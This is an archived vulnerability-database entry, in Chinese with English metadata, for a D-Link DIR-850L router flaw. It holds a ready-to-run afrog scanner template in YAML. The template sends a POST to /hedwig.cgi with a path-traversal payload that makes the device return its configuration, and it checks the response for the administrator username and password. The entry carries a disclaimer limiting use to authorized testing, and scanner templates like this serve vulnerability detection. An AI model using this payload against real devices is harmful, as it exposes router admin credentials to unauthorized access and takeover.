---
title: 'dlink-850l-password-leak: Dlink 850l Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: Dlink 850l
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/dlink-850l-password-leak.yaml
biupoc_url: https://poc.biu.life/ti/wAPPjmFQUvcF5kBbHNkWHzEnxfq9ygC_ihHnrEqqBmSbH3wXmIZQJELsLiAErJzc3i5TsuDrrDA-00V2gHYH3DSSF3otxyHcbDOSwFwl
references:
- https://pierrekim.github.io/blog/2017-09-08-dlink-850l-mydlink-cloud-0days-vulnerabilities.html
- https://thehackernews.com/2017/09/d-link-router-hacking.html
- https://www.dlink.com/en/support/support-news/2017/september/18/dir-850l-rev-ax-bx--multiple-security-vulnerability-report
- https://securityaffairs.com/62937/hacking/d-link-dir-850l-zero-day.html
- https://www.securityweek.com/unpatched-d-link-router-vulnerabilities-disclosed/
- https://ssd-disclosure.com/ssd-advisory-d-link-850l-multiple-vulnerabilities-hack2win-contest/
- https://pentest-tools.com/vulnerabilities-exploits/d-link-dir-850l-reva1-120-revb1-220-xss-backdoor-code-execution-vulnerabilities_7501
- https://www.exploit-db.com/exploits/43143
- https://pierrekim.github.io/blog/2017-09-21-update-dlink-850l-mydlink-cloud-0days-vulnerabilities.html
- https://nvd.nist.gov/vuln/detail/CVE-2017-14417
---

# dlink-850l-password-leak: Dlink 850l Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wAPPjmFQUvcF5kBbHNkWHzEnxfq9ygC_ihHnrEqqBmSbH3wXmIZQJELsLiAErJzc3i5TsuDrrDA-00V2gHYH3DSSF3otxyHcbDOSwFwl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dlink 850l
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

当Dlink 850l的目录浏览功能开启时，攻击者可以通过访问/hedwig.cgi来获取设备的配置信息，包括管理员密码。

## PoC

```yaml
id: dlink-850l-password-leak

info:
  name: Dlink 850l Information Disclosure
  author: cc_ci
  severity: high
  verified: true
  description: |-
    当Dlink 850l的目录浏览功能开启时，攻击者可以通过访问/hedwig.cgi来获取设备的配置信息，包括管理员密码。
  tags: dlink,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: POST
      path: /hedwig.cgi
      headers:
        Content-Type: text/xml
        Cookie: uid=R8tBjwtFc8
      body: <?xml version="1.0" encoding="utf-8"?><postxml><module><service>../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml</service></module></postxml>
    expression: response.status == 200 && response.content_type.contains("xml") && response.body.bcontains(b"</usrid>") && response.body.bcontains(b"</password>") && response.body.bcontains(b"<result>OK</result>")
expression: r0()
```

独立文件：[`pocs/2025/2025_dlink-850l-password-leak-dlink-850l-information-disclosure.yaml`](../../pocs/2025/2025_dlink-850l-password-leak-dlink-850l-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/dlink-850l-password-leak.yaml
- https://pierrekim.github.io/blog/2017-09-08-dlink-850l-mydlink-cloud-0days-vulnerabilities.html
- https://thehackernews.com/2017/09/d-link-router-hacking.html
- https://www.dlink.com/en/support/support-news/2017/september/18/dir-850l-rev-ax-bx--multiple-security-vulnerability-report
- https://securityaffairs.com/62937/hacking/d-link-dir-850l-zero-day.html
- https://www.securityweek.com/unpatched-d-link-router-vulnerabilities-disclosed/
- https://ssd-disclosure.com/ssd-advisory-d-link-850l-multiple-vulnerabilities-hack2win-contest/
- https://pentest-tools.com/vulnerabilities-exploits/d-link-dir-850l-reva1-120-revb1-220-xss-backdoor-code-execution-vulnerabilities_7501
- https://www.exploit-db.com/exploits/43143
- https://pierrekim.github.io/blog/2017-09-21-update-dlink-850l-mydlink-cloud-0days-vulnerabilities.html
- https://nvd.nist.gov/vuln/detail/CVE-2017-14417
